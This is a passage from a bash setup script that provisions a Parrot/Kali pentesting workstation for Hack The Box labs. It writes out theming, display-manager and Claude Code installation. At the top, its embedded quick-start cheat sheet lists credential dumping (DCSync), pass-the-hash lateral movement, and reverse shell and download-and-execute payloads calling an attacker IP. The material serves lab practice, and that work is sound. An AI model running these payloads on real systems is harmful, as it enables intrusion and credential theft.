bloodhound-python -c All -u user -p pass -d domain.local -ns 10.10.10.1
```

### 3. Credential Dumping
```bash
# DCSync attack
secretsdump domain.local/admin:pass@10.10.10.1 -just-dc

# Remote SAM dump
secretsdump admin:pass@10.10.10.50
```

### 4. Lateral Movement
```bash
# PSExec
psexec domain.local/admin:pass@10.10.10.50

# WMI
wmiexec domain.local/admin:pass@10.10.10.50

# Pass-the-Hash
wmiexec -hashes :nthash domain.local/admin@10.10.10.50
```

## WEB APPLICATION WORKFLOW

### 1. Subdomain Enumeration
```bash
subfinder -d target.com -o subs.txt
```

### 2. HTTP Probing
```bash
httpx -l subs.txt -tech-detect -title -status-code -o live.txt
```

### 3. Directory Bruteforce
```bash
# Using shortcut
dirscan https://target.com

# Manual ffuf
ffuf -u https://target.com/FUZZ -w ~/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt
```

### 4. Vulnerability Scanning
```bash
nuclei -l live.txt -t ~/tools/repos/nuclei-templates/
```

## REVERSE SHELL HANDLING

### Start Penelope Listener
```bash
penelope -i tun0 4444
```

### Common Payloads

#### Bash
```bash
bash -i >& /dev/tcp/10.10.14.5/4444 0>&1
```

#### Python
```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.5",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("bash")'
```

#### PowerShell
```powershell
powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.5/shell.ps1')"
```

## FILE TRANSFER TECHNIQUES

### From Attacker to Target

#### HTTP Server (attacker)
```bash
cd ~/engagements/machine/www
serve 8000
```

#### Download (target - Linux)
```bash
wget http://10.10.14.5:8000/linpeas.sh
curl -O http://10.10.14.5:8000/linpeas.sh
```

#### Download (target - Windows)
```powershell
certutil -urlcache -f http://10.10.14.5:8000/winpeas.exe winpeas.exe
Invoke-WebRequest -Uri http://10.10.14.5:8000/winpeas.exe -OutFile winpeas.exe
```

### From Target to Attacker

#### SMB Server (attacker)
```bash
smbserve share . -smb2support -username user -password pass
```

#### Upload (target - Windows)
```cmd
copy file.txt \\10.10.14.5\share\
```

## PRIVILEGE ESCALATION

### Linux
```bash
# Transfer and run linPEAS
wget http://10.10.14.5:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh | tee linpeas_output.txt
```

### Windows
```powershell
# Transfer and run winPEAS
certutil -urlcache -f http://10.10.14.5:8000/winpeas.exe winpeas.exe
.\winpeas.exe
```

## UPDATE COMMANDS

### Go Tools
```bash
cd ~/go/bin
go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest
go install -v github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest
go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest
```

### Python Tools
```bash
pip3 install -U --break-system-packages impacket bloodhound netexec
pipx upgrade-all
```

### Git Repositories
```bash
cd ~/tools/repos
for repo in */; do cd "$repo" && git pull && cd ..; done
```

---

**Version:** ShellShock
EOFDOC
echo "**Created:** $(date)" >> "$DOCS_DIR/QUICK-START.txt"
log_success "QUICK-START.txt created"
log_success "All documentation files created"

# Clone supplemental scripts to Desktop
log_info "Cloning supplemental scripts from GitHub..."
TEMP_CLONE="/tmp/shellshock-supplementals"
rm -rf "$TEMP_CLONE"

log_info "Git clone starting (this may take a moment)..."
# Use timeout to prevent hanging (60 second timeout)
if timeout 60 git clone --depth 1 --branch main https://github.com/Jamie-loring/ShellShock.git "$TEMP_CLONE" 2>&1 | tee -a "$LOG_FILE"; then
    log_success "Repository cloned successfully"
    if [[ -d "$TEMP_CLONE/supplimentals" ]]; then
        mkdir -p "$USER_HOME/Desktop/ShellShock-Scripts"
        cp -r "$TEMP_CLONE/supplimentals"/* "$USER_HOME/Desktop/ShellShock-Scripts/"
        chown -R "$USERNAME":"$USERNAME" "$USER_HOME/Desktop/ShellShock-Scripts"

        # Fix filenames with spaces (prevents execution errors)
        if [[ -f "$USER_HOME/Desktop/ShellShock-Scripts/end engagement.sh" ]]; then
            mv "$USER_HOME/Desktop/ShellShock-Scripts/end engagement.sh" \
               "$USER_HOME/Desktop/ShellShock-Scripts/end-engagement.sh"
            log_info "Renamed 'end engagement.sh' -> 'end-engagement.sh'"
        fi

        # Fix tools-update.sh to point to correct repos directory
        if [[ -f "$USER_HOME/Desktop/ShellShock-Scripts/tools-update.sh" ]]; then
            sed -i 's|TOOLS_DIR="$HOME/tools"|TOOLS_DIR="$HOME/tools/repos"|' \
                "$USER_HOME/Desktop/ShellShock-Scripts/tools-update.sh"
            log_info "Fixed TOOLS_DIR path in tools-update.sh"
        fi

        # Ensure end-engagement.sh clears Firefox saved passwords
        END_ENGAGE="$USER_HOME/Desktop/ShellShock-Scripts/end-engagement.sh"
        if [[ -f "$END_ENGAGE" ]]; then
            if ! grep -q "logins.json" "$END_ENGAGE"; then
                sed -i '/cookies\.sqlite/a\        find "$FIREFOX_PROFILES" -type f -name "logins.json" -exec rm -f {} \\; 2>/dev/null\n        find "$FIREFOX_PROFILES" -type f -name "key4.db" -exec rm -f {} \\; 2>/dev/null\n        find "$FIREFOX_PROFILES" -type f -name "signons.sqlite" -exec rm -f {} \\; 2>/dev/null\n        echo "    ✓ Firefox saved usernames/passwords cleared"' "$END_ENGAGE"
                log_info "Added Firefox saved password cleanup to end-engagement.sh"
            fi
        fi

        # Make all scripts executable
        find "$USER_HOME/Desktop/ShellShock-Scripts" -type f -name "*.sh" -exec chmod +x {} \;

        SCRIPT_COUNT=$(find "$USER_HOME/Desktop/ShellShock-Scripts" -type f -name "*.sh" | wc -l)
        log_success "Installed $SCRIPT_COUNT supplemental scripts to Desktop/ShellShock-Scripts"

        # Overwrite VBox installer with fixed version (apt-first, ISO as fallback)
        # The repo version ISO-only method fails on kernel mismatch
        log_info "Installing fixed VBox Guest Additions installer..."
        cat > "$USER_HOME/Desktop/ShellShock-Scripts/install_vbox_additions.sh" << 'VBOXEOF'
#!/bin/bash
# ============================================
# VirtualBox Guest Additions Installer
# apt method first, ISO as fallback
# ShellShock
# ============================================

set -euo pipefail

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

log_info()    { echo -e "${GREEN}[+]${NC} $1"; }
log_warn()    { echo -e "${YELLOW}[!]${NC} $1"; }
log_error()   { echo -e "${RED}[-]${NC} $1"; }
log_section() { echo -e "\n${CYAN}[*] $1${NC}"; }

if [[ $EUID -ne 0 ]]; then
    log_error "Run with sudo"
    exit 1
fi

log_section "VirtualBox Guest Additions Installer"

if ! dmidecode -s system-product-name 2>/dev/null | grep -qi "VirtualBox"; then
    log_warn "Does not appear to be a VirtualBox VM"
    read -p "Continue anyway? (y/n): " -n 1 -r; echo
    [[ $REPLY =~ ^[Yy]$ ]] || exit 1
fi

ALREADY_INSTALLED=false
command -v VBoxClient &>/dev/null && ALREADY_INSTALLED=true
dpkg -l virtualbox-guest-utils 2>/dev/null | grep -q "^ii" && ALREADY_INSTALLED=true
[[ -f /usr/sbin/VBoxService ]] && ALREADY_INSTALLED=true

if [[ "$ALREADY_INSTALLED" == "true" ]]; then
    INSTALLED_VER=$(VBoxClient --version 2>/dev/null | head -n1 || echo "unknown")
    log_info "Already installed: $INSTALLED_VER"
    read -p "Reinstall? (y/n): " -n 1 -r; echo
    [[ $REPLY =~ ^[Yy]$ ]] || exit 0
fi

try_apt_install() {
    log_section "Method 1: apt (pre-built modules)"
    apt-get update -qq
    DEBIAN_FRONTEND=noninteractive apt-get install -y \
        virtualbox-guest-x11 \
        virtualbox-guest-utils \
        virtualbox-guest-dkms 2>&1 && return 0 || return 1
}

try_iso_install() {
    log_section "Method 2: ISO from Oracle"
    apt-get install -y build-essential dkms "linux-headers-$(uname -r)" gcc make perl

    VBOX_VERSION=""
    VBOX_VERSION=$(dmidecode -s system-version 2>/dev/null | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -n1 || true)
    [[ -z "$VBOX_VERSION" ]] && VBOX_VERSION=$(dmidecode -s bios-version 2>/dev/null | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -n1 || true)
    [[ -z "$VBOX_VERSION" ]] && VBOX_VERSION=$(wget -qO- https://download.virtualbox.org/virtualbox/LATEST.TXT 2>/dev/null || true)
    [[ -z "$VBOX_VERSION" ]] && VBOX_VERSION="7.1.4"
    log_info "Target version: $VBOX_VERSION"

    ISO_URL="https://download.virtualbox.org/virtualbox/${VBOX_VERSION}/VBoxGuestAdditions_${VBOX_VERSION}.iso"
    ISO_FILE="/tmp/VBoxGuestAdditions_${VBOX_VERSION}.iso"

    if [[ ! -f "$ISO_FILE" ]]; then
        wget --progress=bar:force --timeout=120 "$ISO_URL" -O "$ISO_FILE" 2>&1 || {
            ISO_URL="https://download.virtualbox.org/virtualbox/7.1.4/VBoxGuestAdditions_7.1.4.iso"
            ISO_FILE="/tmp/VBoxGuestAdditions_7.1.4.iso"
            wget --progress=bar:force --timeout=120 "$ISO_URL" -O "$ISO_FILE" 2>&1 || return 1
        }
    fi

    ISO_SIZE=$(stat -c%s "$ISO_FILE" 2>/dev/null || echo "0")
    [[ "$ISO_SIZE" -lt 10000000 ]] && { log_error "ISO too small — bad download"; rm -f "$ISO_FILE"; return 1; }

    MOUNT_POINT="/mnt/vbox-guest-additions"
    mkdir -p "$MOUNT_POINT"
    mountpoint -q "$MOUNT_POINT" && umount "$MOUNT_POINT"
    mount -o loop,ro "$ISO_FILE" "$MOUNT_POINT" || return 1

    ISO_EXIT=0
    sh "$MOUNT_POINT/VBoxLinuxAdditions.run" --nox11 2>&1 || ISO_EXIT=$?
    umount "$MOUNT_POINT" 2>/dev/null; rmdir "$MOUNT_POINT" 2>/dev/null

    if [[ $ISO_EXIT -eq 0 ]] || [[ $ISO_EXIT -eq 2 ]]; then
        rm -f "$ISO_FILE"; return 0
    else
        log_error "ISO installer failed (exit $ISO_EXIT)"
        return 1
    fi
}

INSTALL_SUCCESS=false
try_apt_install && INSTALL_SUCCESS=true || { try_iso_install && INSTALL_SUCCESS=true; }

log_section "Verifying"
lsmod | grep -q vboxguest && log_info "✓ vboxguest module loaded" || log_warn "Module not loaded yet (reboot needed)"
command -v VBoxClient &>/dev/null && log_info "✓ VBoxClient: $(VBoxClient --version 2>/dev/null | head -n1)" || log_warn "VBoxClient not found"

echo ""
if [[ "$INSTALL_SUCCESS" == true ]]; then
    echo -e "${GREEN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
    echo -e "${GREEN}  VirtualBox Guest Additions Installed!${NC}"
    echo -e "${GREEN}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
    echo ""
    echo "After reboot: Devices → Shared Clipboard → Bidirectional"
    read -p "Reboot now? (y/n): " -n 1 -r; echo
    [[ $REPLY =~ ^[Yy]$ ]] && { sleep 2; reboot; }
else
    echo -e "${RED}  Both methods failed${NC}"
    echo "Manual: sudo apt-get install -y virtualbox-guest-x11 virtualbox-guest-utils virtualbox-guest-dkms"
fi
VBOXEOF
        chmod +x "$USER_HOME/Desktop/ShellShock-Scripts/install_vbox_additions.sh"
        chown "$USERNAME":"$USERNAME" "$USER_HOME/Desktop/ShellShock-Scripts/install_vbox_additions.sh"
        log_info "VBox installer updated with apt-first fallback method"
    else
        log_warn "Supplemental scripts directory not found in repository"
    fi
    rm -rf "$TEMP_CLONE"
else
    CLONE_EXIT=$?
    if [[ $CLONE_EXIT -eq 124 ]]; then
        log_warn "Git clone timed out after 60 seconds (network issue?)"
    else
        log_warn "Failed to clone supplemental scripts (exit code: $CLONE_EXIT)"
    fi
    log_warn "Supplemental scripts not installed (non-critical, continuing)"
    rm -rf "$TEMP_CLONE"
fi

# Set ownership on all documentation
chown -R "$USERNAME":"$USERNAME" "$DOCS_DIR"
log_success "Created documentation in $DOCS_DIR/"
log_info "  - ALIASES.txt"
log_info "  - HTB-WORKFLOW.txt"
log_info "  - IMPACKET.txt"
log_info "  - TOOLS.txt"
log_info "  - QUICK-START.txt"
log_success "Phase 13 completed successfully"

# ============================================
# PHASE 14: DESKTOP THEME & APPEARANCE
# ============================================
log_section "Phase 14: Applying Parrot/HTB Desktop Theme"

# Install theme packages first — can't apply what isn't installed
log_info "Installing theme packages..."
THEME_PACKAGES=(
    "parrot-themes"
    "papirus-icon-theme"
    "parrot-wallpapers"
    "mate-themes"
    "caja-open-terminal"
)
for pkg in "${THEME_PACKAGES[@]}"; do
    if dpkg -l "$pkg" 2>/dev/null | grep -q "^ii"; then
        log_skip "$pkg already installed"
    else
        DEBIAN_FRONTEND=noninteractive apt-get install -y -qq "$pkg" 2>&1 | tee -a "$LOG_FILE" && \
            log_info "Installed: $pkg" || \
            log_warn "Could not install: $pkg (non-critical)"
    fi
done

# Write GTK3 dark theme config directly (no DBUS needed)
log_info "Writing GTK3 dark theme config..."
mkdir -p "$USER_HOME/.config/gtk-3.0"
cat > "$USER_HOME/.config/gtk-3.0/settings.ini" << 'EOF'
[Settings]
gtk-application-prefer-dark-theme=1
gtk-theme-name=BlackMATE
gtk-icon-theme-name=Papirus-Dark
gtk-font-name=Sans 10
EOF

# GTK4
mkdir -p "$USER_HOME/.config/gtk-4.0"
cat > "$USER_HOME/.config/gtk-4.0/settings.ini" << 'EOF'
[Settings]
gtk-application-prefer-dark-theme=1
gtk-theme-name=BlackMATE
gtk-icon-theme-name=Papirus-Dark
gtk-font-name=Sans 10
EOF

# Write MATE dconf overrides directly to keyfile (no live session needed)
log_info "Writing MATE dconf keyfile overrides..."
mkdir -p /etc/dconf/db/local.d
cat > /etc/dconf/db/local.d/01-mate-theme << 'EOF'
[org/mate/interface]
gtk-theme='BlackMATE'
icon-theme='Papirus-Dark'
font-name='Sans 10'

[org/mate/marco/general]
theme='BlackMATE'

[org/mate/background]
picture-filename='/usr/share/backgrounds/parrot/parrot.jpg'
picture-options='zoom'
color-shading-type='solid'
primary-color='#0a0e14'
EOF

# Update dconf database
if command_exists dconf; then
    dconf update 2>/dev/null || true
    log_info "dconf database updated"
fi

# Qt dark mode
mkdir -p "$USER_HOME/.config/qt5ct"
cat > "$USER_HOME/.config/qt5ct/qt5ct.conf" << 'EOF'
[Appearance]
color_scheme_path=/usr/share/qt5ct/colors/darker.conf
style=Adwaita-Dark
EOF

# Create an autostart script that fires gsettings on first login
# This catches anything dconf missed due to no live session
log_info "Creating theme-apply autostart script..."
mkdir -p "$USER_HOME/.config/autostart"
cat > "$USER_HOME/.config/autostart/shellshock-theme.desktop" << 'EOF'
[Desktop Entry]
Type=Application
Name=ShellShock Theme Apply
Exec=/bin/bash /home/PLACEHOLDER/.config/shellshock-theme-apply.sh
Hidden=false
NoDisplay=true
X-MATE-Autostart-Phase=Desktop
EOF
# Replace placeholder with actual username
sed -i "s|PLACEHOLDER|$USERNAME|g" "$USER_HOME/.config/autostart/shellshock-theme.desktop"

# Write the actual theme apply script
cat > "$USER_HOME/.config/shellshock-theme-apply.sh" << 'THEMEOF'
#!/bin/bash
# ShellShock - Apply MATE theme on first login
# Runs once via autostart to set gsettings with live DBUS

FLAGFILE="$HOME/.config/.shellshock-theme-applied"
[[ -f "$FLAGFILE" ]] && exit 0

# Apply MATE theme
gsettings set org.mate.interface gtk-theme 'BlackMATE' 2>/dev/null || \
    gsettings set org.mate.interface gtk-theme 'Adwaita-dark' 2>/dev/null || true
gsettings set org.mate.interface icon-theme 'Papirus-Dark' 2>/dev/null || true
gsettings set org.mate.Marco.general theme 'BlackMATE' 2>/dev/null || \
    gsettings set org.mate.Marco.general theme 'Adwaita-dark' 2>/dev/null || true

# Set wallpaper — prefer HTB/Parrot themed ones
WALLPAPER=""
for wp in \
    /usr/share/backgrounds/hackthebox.jpg \
    /usr/share/backgrounds/htb.jpg \
    /usr/share/backgrounds/htb-alt.jpg \
    /usr/share/backgrounds/parrot-abstract.jpg \
    /usr/share/backgrounds/parrot-glitch.jpg \
    /usr/share/backgrounds/parrot-splash.jpg \
    /usr/share/backgrounds/macaw.jpg \
    /usr/share/backgrounds/*.jpg; do
    if [[ -f "$wp" ]]; then
        WALLPAPER="$wp"
        break
    fi
done

if [[ -n "$WALLPAPER" ]]; then
    gsettings set org.mate.background picture-filename "$WALLPAPER" 2>/dev/null || true
    gsettings set org.mate.background picture-options 'zoom' 2>/dev/null || true
fi

# Apply HTB terminal colors and set as default profile
if command -v mate-terminal &>/dev/null; then
    # Create HTB-Pwnbox profile
    PROFILE_LIST=$(gsettings get org.mate.terminal.global profile-list 2>/dev/null || echo "['default']")
    if [[ ! "$PROFILE_LIST" =~ "htb-pwnbox" ]]; then
        NEW_LIST=$(echo "$PROFILE_LIST" | sed "s/]$/, 'htb-pwnbox']/")
        gsettings set org.mate.terminal.global profile-list "$NEW_LIST" 2>/dev/null || true
    fi

    gsettings set org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/ visible-name 'HTB Pwnbox' 2>/dev/null || true
    gsettings set org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/ use-theme-colors false 2>/dev/null || true
    gsettings set org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/ background-color '#0a0e14' 2>/dev/null || true
    gsettings set org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/ foreground-color '#9fef00' 2>/dev/null || true
    gsettings set org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/ bold-color '#9fef00' 2>/dev/null || true
    gsettings set org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/ use-system-font false 2>/dev/null || true
    gsettings set org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/ font 'Monospace 11' 2>/dev/null || true
    gsettings set org.mate.terminal.profile:/org/mate/terminal/profiles/htb-pwnbox/ palette '#0a0e14:#ff3333:#9fef00:#ffaf00:#0a84ff:#ff6ac1:#5ccfe6:#ffffff:#555555:#ff6666:#9fef00:#ffcc00:#0a84ff:#ff6ac1:#5ccfe6:#ffffff' 2>/dev/null || true

    # Set HTB-Pwnbox as the default profile so every terminal opens with it
    gsettings set org.mate.terminal.global default-profile 'htb-pwnbox' 2>/dev/null || true
fi

# Force live session to reload theme and wallpaper
if command -v mate-settings-daemon &>/dev/null; then
    pkill -x mate-settings-daemon 2>/dev/null || true
    sleep 1
    mate-settings-daemon &
fi

# Mark as applied
touch "$FLAGFILE"
THEMEOF

chmod +x "$USER_HOME/.config/shellshock-theme-apply.sh"
chown -R "$USERNAME":"$USERNAME" \
    "$USER_HOME/.config/gtk-3.0" \
    "$USER_HOME/.config/gtk-4.0" \
    "$USER_HOME/.config/qt5ct" \
    "$USER_HOME/.config/autostart/shellshock-theme.desktop" \
    "$USER_HOME/.config/shellshock-theme-apply.sh" \
    2>/dev/null || true

log_success "Desktop theme configured — will fully apply on next login"

# ============================================
# PHASE 15: FINAL SYSTEM CONFIGURATION
# ============================================
log_section "Phase 15: Final System Configuration"

# Remove KDE/Plasma if present — it hijacks the session from MATE
# IMPORTANT: autoremove is intentionally NOT used here — it pulls shared
# deps like network-manager as collateral. Purge only explicit KDE packages.
log_info "Checking for KDE/Plasma packages..."
KDE_PACKAGES=(
    "kde-plasma-desktop"
    "plasma-desktop"
    "plasma-workspace"
    "kde-standard"
    "kde-full"
    "kubuntu-desktop"
    "sddm"
    "plasma-nm"
    "plasma-pa"
    "kwin-x11"
    "kwin-common"
    "kdeconnect"
    "konsole"
)

# Packages that must never be removed regardless of KDE deps
PROTECTED_PACKAGES=(
    "network-manager"
    "network-manager-gnome"
    "caja"
    "caja-common"
    "mate-desktop"
    "mate-panel"
    "mate-session-manager"
    "mate-settings-daemon"
    "lightdm"
)

# Pin protected packages before touching anything
log_info "Pinning protected packages before KDE removal..."
for pkg in "${PROTECTED_PACKAGES[@]}"; do
    if dpkg -l "$pkg" 2>/dev/null | grep -q "^ii"; then
        apt-mark hold "$pkg" 2>/dev/null || true
    fi
done

KDE_FOUND=()
for pkg in "${KDE_PACKAGES[@]}"; do
    if dpkg -l "$pkg" 2>/dev/null | grep -q "^ii"; then
        KDE_FOUND+=("$pkg")
    fi
done

# Safety net (Parrot 7 ships KDE Plasma + SDDM by default): never pull KDE/SDDM
# out from under the box unless a working MATE session and LightDM greeter are
# installed first — otherwise the next boot has no login screen.
mate_session_ready() {
    [[ -f /usr/share/xsessions/mate.desktop ]] && command_exists mate-session \
        && command_exists mate-settings-daemon && command_exists lightdm
}
if [[ ${#KDE_FOUND[@]} -gt 0 ]]; then
    # Always install the full MATE core here, even if mate-session already exists:
    # Phase 1 only adds a handful of MATE packages, which leaves no settings
    # daemon/schemas and no cursor theme (invisible mouse pointer).
    log_info "KDE detected — installing full MATE core + LightDM before removing it..."
    apt-get install "${APT_OPTS[@]}" mate-desktop-environment-core mate-settings-daemon \
        mate-icon-theme dmz-cursor-theme lightdm 2>&1 | tee -a "$LOG_FILE" || true
    package_installed slick-greeter || package_installed lightdm-gtk-greeter \
        || apt_install_if_available lightdm-gtk-greeter || true
fi

if [[ ${#KDE_FOUND[@]} -gt 0 ]] && ! mate_session_ready; then
    log_error "MATE session or LightDM still missing — NOT removing KDE (would leave no usable login screen)."
    log_warn "Install mate-desktop-environment-core + lightdm manually, then re-run to finish the switch."
elif [[ ${#KDE_FOUND[@]} -gt 0 ]]; then
    log_warn "KDE/Plasma packages found, removing: ${KDE_FOUND[*]}"
    DEBIAN_FRONTEND=noninteractive apt-get purge -y "${KDE_FOUND[@]}" 2>&1 | tee -a "$LOG_FILE" || true
    log_info "KDE/Plasma removed"
else
    log_skip "No KDE/Plasma packages found"
fi

# If LightDM got removed as KDE-purge collateral, put it back
if [[ ${#KDE_FOUND[@]} -gt 0 ]] && ! command_exists lightdm; then
    log_warn "LightDM missing after KDE removal — reinstalling"
    apt-get install "${APT_OPTS[@]}" lightdm lightdm-gtk-greeter 2>&1 | tee -a "$LOG_FILE" || true
fi

# Make LightDM the display manager whenever it's installed. Done after any KDE
# purge, unconditionally: if display-manager.service is still the SDDM alias when
# SDDM is purged, the link dangles and the box boots to a bare tty.
if command_exists lightdm; then
    log_info "Setting LightDM as the display manager..."
    if ! package_installed lightdm-gtk-greeter && ! package_installed slick-greeter \
       && ! package_installed lightdm-settings && ! ls /usr/share/xgreeters/*.desktop &>/dev/null; then
        apt-get install "${APT_OPTS[@]}" lightdm-gtk-greeter 2>&1 | tee -a "$LOG_FILE" || log_warn "No LightDM greeter could be installed"
    fi
    echo "/usr/sbin/lightdm" > /etc/X11/default-display-manager
    echo "set shared/default-x-display-manager lightdm" | debconf-communicate &>/dev/null || true
    for dm in sddm gdm3 plasmalogin; do
        systemctl disable "$dm" &>/dev/null || true
    done
    rm -f /etc/systemd/system/display-manager.service
    systemctl enable lightdm 2>&1 | tee -a "$LOG_FILE" || true
    ln -sf /lib/systemd/system/lightdm.service /etc/systemd/system/display-manager.service
    systemctl set-default graphical.target &>/dev/null || true
    if [[ "$(readlink -f /etc/systemd/system/display-manager.service)" == */lightdm.service ]]; then
        log_success "LightDM is the display manager"
    else
        log_error "display-manager.service does not point at LightDM — desktop may not start; run: sudo systemctl enable lightdm --force"
    fi
fi

# Cursor theme: KDE's default (breeze) may be gone and MATE's own theme dir can
# lack cursors, which leaves an invisible pointer. Point the system default at
# DMZ-White when MATE's theme has no cursors.
if [[ ! -d /usr/share/icons/mate/cursors ]]; then
    package_installed dmz-cursor-theme || apt-get install "${APT_OPTS[@]}" dmz-cursor-theme 2>&1 | tee -a "$LOG_FILE" || true
    if [[ -f /usr/share/icons/DMZ-White/cursor.theme ]]; then
        update-alternatives --set x-cursor-theme /usr/share/icons/DMZ-White/cursor.theme 2>&1 | tee -a "$LOG_FILE" || true
        # MATE reads its own setting, not the alternative — override its default too
        printf "[org.mate.peripheral-mouse]\ncursor-theme='DMZ-White'\n" > /usr/share/glib-2.0/schemas/99_shellshock-cursor.gschema.override
        glib-compile-schemas /usr/share/glib-2.0/schemas/ 2>&1 | tee -a "$LOG_FILE" || true
        log_info "Default cursor theme set to DMZ-White"
    fi
fi

# Unpin protected packages
log_info "Releasing protected package pins..."
for pkg in "${PROTECTED_PACKAGES[@]}"; do
    apt-mark unhold "$pkg" 2>/dev/null || true
done

# Verify network-manager survived — reinstall if missing
if ! dpkg -l network-manager 2>/dev/null | grep -q "^ii"; then
    log_warn "network-manager missing after KDE removal — reinstalling..."
    DEBIAN_FRONTEND=noninteractive apt-get install -y network-manager 2>&1 | tee -a "$LOG_FILE"
    systemctl enable NetworkManager 2>/dev/null || true
    systemctl start NetworkManager 2>/dev/null || true
    log_info "network-manager restored"
else
    log_info "network-manager intact"
fi

# Ensure mate-terminal is installed and set as default
log_info "Setting mate-terminal as default terminal..."
if ! dpkg -l mate-terminal 2>/dev/null | grep -q "^ii"; then
    DEBIAN_FRONTEND=noninteractive apt-get install -y mate-terminal 2>&1 | tee -a "$LOG_FILE"
fi
update-alternatives --set x-terminal-emulator /usr/bin/mate-terminal 2>/dev/null || \
    update-alternatives --install /usr/bin/x-terminal-emulator x-terminal-emulator /usr/bin/mate-terminal 50 2>/dev/null || true
log_info "mate-terminal set as default"

# Enforce MATE as the default session in LightDM
log_info "Configuring LightDM to default to MATE session..."
if [[ -f /etc/lightdm/lightdm.conf ]]; then
    # Set autologin session and greeter default to MATE
    if grep -q "^\[Seat\|^\[seat" /etc/lightdm/lightdm.conf; then
        sed -i '/^\[Seat/,/^\[/ s/^#*user-session=.*/user-session=mate/' /etc/lightdm/lightdm.conf
        if ! grep -q "^user-session=mate" /etc/lightdm/lightdm.conf; then
            sed -i '/^\[Seat/a user-session=mate' /etc/lightdm/lightdm.conf
        fi
    else
        echo "" >> /etc/lightdm/lightdm.conf
        echo "[Seat:*]" >> /etc/lightdm/lightdm.conf
        echo "user-session=mate" >> /etc/lightdm/lightdm.conf
    fi
    log_info "LightDM user-session set to mate"
else
    # Create config from scratch
    mkdir -p /etc/lightdm
    cat > /etc/lightdm/lightdm.conf << 'EOF'
[Seat:*]
user-session=mate
EOF
    log_info "LightDM config created with MATE session"
fi

# Also set the user's default session via AccountsService
mkdir -p /var/lib/AccountsService/users
if [[ -f "/var/lib/AccountsService/users/$USERNAME" ]]; then
    # Update existing entry
    if grep -q "^Session=" "/var/lib/AccountsService/users/$USERNAME"; then
        sed -i 's/^Session=.*/Session=mate/' "/var/lib/AccountsService/users/$USERNAME"
    else
        sed -i '/^\[User\]/a Session=mate' "/var/lib/AccountsService/users/$USERNAME"
    fi
else
    cat > "/var/lib/AccountsService/users/$USERNAME" << EOF
[User]
Session=mate
SystemAccount=false
EOF
fi
log_info "AccountsService session set to MATE for $USERNAME"

# Write .dmrc as final fallback — this is what the session picker reads
echo "[Desktop]
Session=mate" > "$USER_HOME/.dmrc"
chown "$USERNAME":"$USERNAME" "$USER_HOME/.dmrc"
log_info ".dmrc set to MATE session"

# Ensure Caja always manages the MATE desktop on login
log_info "Configuring Caja desktop autostart..."
AUTOSTART_DIR="$USER_HOME/.config/autostart"
mkdir -p "$AUTOSTART_DIR"
cat > "$AUTOSTART_DIR/caja-desktop.desktop" << 'EOF'
[Desktop Entry]
Type=Application
Name=Caja Desktop Manager
Exec=caja --force-desktop
Hidden=false
NoDisplay=false
X-MATE-Autostart-Phase=Desktop
X-MATE-Autostart-Notify=true
EOF
chown -R "$USERNAME":"$USERNAME" "$AUTOSTART_DIR"
log_info "Caja desktop autostart configured"

# Final permission check
chown -R "$USERNAME":"$USERNAME" "$USER_HOME"
log_success "Verified ownership of $USER_HOME"

# Disable built-in 'user' account if exists
if id "user" &>/dev/null && [[ "$USERNAME" != "user" ]]; then
    log_info "Disabling built-in 'user' account..."

    # Lock password
    usermod -L user

    # Expire account
    usermod -e 1 user

    # Set shell to nologin
    usermod -s /usr/sbin/nologin user

    # Hide from display manager
    mkdir -p /var/lib/AccountsService/users
    cat > /var/lib/AccountsService/users/user << 'EOF'
[User]
SystemAccount=true
EOF

    log_success "'user' account disabled"
fi


# ============================================
# PHASE 16: CLAUDE CODE CLI
# ============================================
log_section "Phase 16: Installing Claude Code CLI"

# Native installer (Anthropic's recommended method; auto-updates itself).
# Installs per-user to ~/.local/bin/claude — run it as the target user.
if as_user "command -v claude" &>/dev/null || [[ -x "$USER_HOME/.local/bin/claude" ]]; then
    log_skip "Claude Code already installed: $(as_user 'claude --version' 2>/dev/null | head -1)"
else
    log_info "Installing Claude Code (native installer)..."
    if as_user "curl -fsSL https://claude.ai/install.sh | bash" 2>&1 | tee -a "$LOG_FILE"; then
        log_success "Claude Code installed: $(as_user '~/.local/bin/claude --version' 2>/dev/null | head -1)"
    else
        log_warn "Claude Code install failed — run as $USERNAME: curl -fsSL https://claude.ai/install.sh | bash"
    fi
fi

# Drop default CLAUDE.md template if none exists in home
if [[ ! -f "$USER_HOME/CLAUDE.md" ]]; then
    cat > "$USER_HOME/CLAUDE.md" << 'EOFCLAUDE'
# ShellShock Environment — Claude Code Standing Instructions

## Context
This is a pentesting workstation running the ShellShock framework on Parrot/Kali.
Tools live in ~/tools/, engagements in ~/engagements/, wordlists in ~/wordlists/.

## Autonomy
Claude can freely read, edit, and run commands. Always get explicit permission before:
- Touching /etc/ or system files outside the engagement scope
- Running scans against any IP (confirm target scope first)
- Deleting engagement data

## Engagement workflow
- ~/engagements/ is encrypted at rest (whole-disk LUKS, or a gocryptfs vault as fallback — run `unlock-engagements` first; it's a no-op if whole-disk encryption already covers it)
- Create new: htb-new <machine>
- Navigate: htb <machine>
- Serve files: cd ~/engagements/<machine>/www && serve 8000
- Lock when done: lock-engagements (no-op under whole-disk encryption)
EOFCLAUDE
